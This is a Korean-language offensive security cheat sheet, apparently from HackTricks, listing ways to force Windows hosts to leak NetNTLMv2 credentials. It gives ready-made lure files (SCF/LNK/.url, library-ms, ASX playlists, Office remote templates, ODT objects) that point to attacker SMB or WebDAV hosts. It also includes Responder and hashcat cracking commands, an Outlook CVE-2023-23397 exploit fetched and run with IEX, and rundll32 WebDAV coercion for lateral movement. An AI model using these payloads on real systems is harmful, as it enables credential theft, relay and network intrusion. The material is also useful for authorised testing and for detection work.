# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>NTLM 자격 증명을 탈취할 수 있는 경로

{{#include ../../banners/hacktricks-training.md}}

**[https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/)에서 얻을 수 있는 훌륭한 아이디어를 모두 확인하세요. 온라인에서 Microsoft Word 파일을 다운로드하는 것부터 NTLM 유출까지 다룹니다. 출처: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md 및 [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>쓰기 가능한 SMB 공유 + Explorer를 통해 트리거되는 UNC 유인 파일(ntlm_theft/SCF/LNK/library-ms/desktop.ini)

**사용자나 예약 작업이 Explorer에서 찾아보는 공유에 파일을 쓸 수 있다면**, 메타데이터가 자신의 UNC를 가리키는 파일(예: `\\ATTACKER\share`)을 배치하세요. 폴더를 표시하면 **암묵적인 SMB 인증**이 트리거되어 리스너에 **NetNTLMv2**가 유출됩니다.<sup>[[1]](#references)</sup>

1. **유인 파일 생성** (SCF/URL/LNK/library-ms/desktop.ini/Office/RTF 등 지원)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **쓰기 가능한 공유에 파일 배치** (피해자가 여는 폴더):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **수신 대기 및 크래킹**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows는 한 번에 여러 파일에 접근할 수 있습니다. Explorer에서 미리 볼 수 있는 파일은 무엇이든(`BROWSE TO FOLDER`) 클릭할 필요가 없습니다.

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows Media Player 재생 목록(.ASX/.WAX)

대상이 자신이 제어하는 Windows Media Player 재생 목록을 열거나 미리 보게 할 수 있다면, 항목이 UNC 경로를 가리키도록 설정해 Net‑NTLMv2를 유출시킬 수 있습니다. WMP는 참조된 미디어를 SMB를 통해 가져오려 시도하며, 이때 암묵적으로 인증합니다.<sup>[[3]](#references)[[4]](#references)</sup>

페이로드 예시:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

수집 및 크래킹 절차:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>ZIP에 포함된 .library-ms를 통한 NTLM 유출(CVE-2025-24071/24055)

Windows Explorer는 ZIP 아카이브 내부에서 직접 연 .library-ms 파일을 안전하지 않은 방식으로 처리합니다. 라이브러리 정의가 원격 UNC 경로(예: \\attacker\share)를 가리키면, ZIP 안의 .library-ms를 찾아보거나 실행하기만 해도 Explorer가 UNC의 항목을 열거하고 공격자에게 NTLM 인증 정보를 보냅니다. 이렇게 얻은 NetNTLMv2는 오프라인에서 크래킹하거나 잠재적으로 릴레이할 수 있습니다.<sup>[[2]](#references)</sup>

공격자 UNC를 가리키는 최소 구성의 .library-ms

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

실행 단계
- 위 XML을 사용해 .library-ms 파일을 만들고(자신의 IP/호스트 이름으로 설정)하세요.
- 파일을 ZIP으로 압축한 다음(Windows에서는 보내기 → 압축(zip) 폴더) 대상에게 전달하세요.
- NTLM 캡처 리스너를 실행하고 피해자가 ZIP 내부의 .library-ms를 열 때까지 기다리세요.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Outlook 일정 알림음 경로(CVE-2023-23397) – 클릭 없이 Net‑NTLMv2 유출

Windows용 Microsoft Outlook은 일정 항목의 확장 MAPI 속성인 PidLidReminderFileParameter를 처리했습니다. 해당 속성이 UNC 경로(예: \\attacker\share\alert.wav)를 가리키면 알림이 울릴 때 Outlook이 SMB 공유에 접속하여, 클릭 없이 사용자의 Net‑NTLMv2를 유출합니다. 2023년 3월 14일에 패치되었지만, 레거시/미패치 시스템과 과거 침해 사고 대응에는 여전히 매우 중요합니다.<sup>[[5]](#references)</sup>

PowerShell(Outlook COM)을 이용한 빠른 악용:

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

리스너 측:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

참고
- 미리 알림이 실행될 때 피해자의 Windows용 Outlook이 실행 중이기만 하면 됩니다.
- 유출되는 것은 오프라인 크래킹이나 릴레이에 사용할 수 있는 Net‑NTLMv2입니다(패스 더 해시는 불가).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>.LNK/.URL 아이콘 기반 제로 클릭 NTLM 유출(CVE‑2025‑50154 – CVE‑2025‑24054 우회)

Windows 탐색기는 바로 가기 아이콘을 자동으로 렌더링합니다. 최근 연구에 따르면 UNC 아이콘 바로 가기에 대한 Microsoft의 2025년 4월 패치 이후에도 바로 가기의 대상을 UNC 경로에 두고 아이콘은 로컬에 유지하면 클릭 없이 NTLM 인증을 유발할 수 있었습니다(패치 우회에 CVE‑2025‑50154가 할당됨). 폴더를 보기만 해도 탐색기가 원격 대상에서 메타데이터를 가져오며, 공격자의 SMB 서버로 NTLM을 전송합니다.<sup>[[6]](#references)</sup>

최소 구성 인터넷 바로 가기 페이로드(.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

PowerShell을 이용한 프로그램 바로 가기 페이로드(.lnk):

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

전달 방법 아이디어
- 바로 가기를 ZIP 파일에 넣고 피해자가 파일을 열어보게 합니다.
- 피해자가 열게 될 쓰기 가능한 공유 폴더에 바로 가기를 둡니다.
- 탐색기가 항목을 미리 보도록 같은 폴더에 다른 유인 파일을 함께 둡니다.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>ExtraData 아이콘 경로를 통한 클릭 없는 .LNK NTLM 유출(CVE‑2026‑25185)

Windows는 실행할 때뿐 아니라 **보기/미리 보기** (아이콘 렌더링) 중에도 `.lnk` 메타데이터를 로드합니다. CVE‑2026‑25185는 **ExtraData** 블록으로 인해 셸이 아이콘 경로를 확인하고 파일 시스템에 접근하는 파싱 경로를 보여줍니다. 이 과정은 **로드 중**에 발생하며, 경로가 원격이면 아웃바운드 NTLM이 전송됩니다.

주요 트리거 조건(`CShellLink::_LoadFromStream`에서 확인됨):
- 아이콘 업데이트 루틴을 호출하는 **DARWIN_PROPS** (`0xa0000006`)를 ExtraData에 포함합니다.
- **TargetUnicode**가 채워진 **ICON_ENVIRONMENT_PROPS** (`0xa0000007`)를 포함합니다.
- 로더는 `TargetUnicode`의 환경 변수를 확장한 다음 결과 경로에 `PathFileExistsW`를 호출합니다.

`TargetUnicode`가 UNC 경로(예: `\\attacker\share\icon.ico`)로 확인되면, 바로 가기가 들어 있는 폴더를 **보기만 해도** 아웃바운드 인증이 발생합니다. 같은 로드 경로는 **인덱싱**과 **백신 검사**로도 실행될 수 있어, 실제로 클릭 없이 유출이 발생할 수 있는 표면이 됩니다.<sup>[[7]](#references)</sup>

이러한 구조를 Windows GUI 없이 생성하거나 검사할 수 있도록 **LnkMeMaybe** 프로젝트에서 연구용 도구(parser/generator/UI)를 제공합니다.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>`davclnt.dll,DavSetCookie`을 통한 WebDAV 인증 강제 및 자격 증명 검증

기본 제공 **WebDAV 클라이언트**를 악용하면 현재 로그온 세션이 임의의 **HTTP/WebDAV** 엔드포인트에 인증하도록 강제할 수 있습니다:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

이 방식이 유용한 이유:
- **공격자가 제어하는 WebDAV 서버**를 대상으로 하면 사용자 지정 클라이언트를 배포하지 않고도 **HTTP를 통한 NTLM**을 유발할 수 있습니다.
- **내부 호스트**를 대상으로 하면 측면 이동을 시작하기 전에 **탈취한 자격 증명이 어디에서 허용되는지 검증**하는 조용한 방법이 됩니다.<sup>[[9]](#references)</sup>
- 이 명령은 **SMB 송신 트래픽이 필터링**되지만 **HTTP/WebDAV**에는 여전히 접근할 수 있을 때 좋은 대안입니다.

운영 참고 사항:
- 원본 호스트에서 **WebClient** 서비스가 실행 중이어야 합니다.
- `rundll32.exe`는 `davclnt.dll`을 로드하고 Windows가 **현재 사용자의 자격 증명**을 사용해 WebDAV 인증을 처리하도록 합니다.<sup>[[10]](#references)</sup>
- 제어하는 인프라를 대상으로 지정한다면, 다음과 같은 NTLM 인식 HTTP 리스너/릴레이를 사용하세요:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

탐지 관점에서 보면, 여러 내부 시스템을 대상으로 `rundll32.exe davclnt.dll,DavSetCookie`를 반복 실행하는 것은 일반적인 사용자 행동이라기보다 **자격 증명 검증/스프레이형 측면 이동 준비**의 강력한 신호입니다.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>WebDAV NTLM 강제를 위한 원격 알림 URI

애플리케이션이 원격으로 설정된 팝업 또는 웹 뷰 주소를 역참조하는 경우, `file://` 주소를 사용하면 **문서를 열거나 실행 파일 페이로드를 전달하지 않고도** 아웃바운드 인증을 강제할 수 있습니다. AOMEI 사례에서는 1픽셀 알림이 원격 `DavWWWRoot` WebDAV 경로를 가리켰습니다. Windows는 해당 주소에 통합 인증을 시도해 NetNTLMv2 챌린지-응답을 노출했습니다. 트리거는 팝업 표시 여부가 아니라 URI 역참조였습니다. 다만 애플리케이션의 URI 처리기, [Windows WebClient 동작](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), 그리고 아웃바운드 인증 정책에도 영향을 받습니다.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

앞서 설명한 명령 기반 강제와 달리, 이 진입점을 사용하려면 [소프트웨어 알림 구성](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger)을 제어할 수 있어야 합니다. 1픽셀 창과 높은 우선순위는 눈에 띄지 않는 알림도 클라이언트가 URI를 역참조하게 할 수 있음을 보여줍니다.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>NTLM을 강제하기 위한 Office 원격 템플릿 삽입(.docx/.dotm)

Office 문서는 외부 템플릿을 참조할 수 있습니다. 첨부 템플릿을 UNC 경로로 설정하면 문서를 열 때 SMB 인증이 이루어집니다.

최소한의 DOCX 관계 변경(word/ 내부):

1) word/settings.xml을 편집하고 첨부 템플릿 참조를 추가합니다:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) word/_rels/settings.xml.rels를 편집하고 rId1337이 UNC를 가리키도록 설정합니다:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) .docx로 다시 패키징해 전달합니다. SMB 캡처 리스너를 실행하고 파일이 열릴 때까지 기다립니다.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>SMB 인증을 위한 ODT 외부 개체

문서 업로드 경로에서 `.odt`는 허용하지만 대상 시스템에서 Office `.docx` 파일을 열지 않는 경우, Office 템플릿 대신 OpenDocument 외부 개체를 사용합니다. Metasploit의 `auxiliary/fileformat/odt_badodt`는 아래와 같은 로드 시 `draw:object` 참조가 `content.xml`에 포함된 ODT를 생성합니다. `LHOST`를 SMB 리스너로 설정하고 허용된 워크플로를 통해 ODT를 업로드한 다음, 사용자나 문서 처리기가 파일을 열 때 나가는 NetNTLMv2 응답을 캡처합니다. 파일 이름 확장자 검사는 이 포함된 URL을 검사하지 않으며, 대상의 인바운드 NTLM 제한이 아웃바운드 인증을 반드시 차단하는 것은 아닙니다.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

캡처 후 NTLM 릴레이 또는 악용 방법은 다음을 참고하세요:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [HTB: Breach – 쓰기 가능한 공유 폴더 미끼 + Responder 캡처 → NetNTLMv2 크래킹 → svc_mssql Kerberoast](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – ZIP .library‑ms 인증 정보 유출(CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16으로 DA 권한 획득(0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — WMP NTLM 유출 → NTFS 접합점을 통한 웹 루트 RCE → FullPowers + GodPotato로 SYSTEM 권한 획득](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5가지 NTLM 취약점: Microsoft의 미패치 권한 상승 위협](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft의 Outlook 권한 상승(CVE‑2023‑23397) 완화 및 PidLidReminderFileParameter를 통한 NTLM 유출 설명](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – 제로 클릭, 한 번의 NTLM: Microsoft 보안 패치 우회(CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: CVE‑2026‑25185 분석](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSec LnkMeMaybe 도구](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – IT 지원팀의 전화: Teams에서 도메인 침해까지, ModeloRAT 캠페인 분석](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.h 헤더](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows Rundll32 WebDAV 요청](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - NetNTLM 해시 탈취에 유용한 위치](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — ODT 외부 개체를 이용한 NTLM 캡처](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group 및 Mandiant – 임시 공급망 변조 조사](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
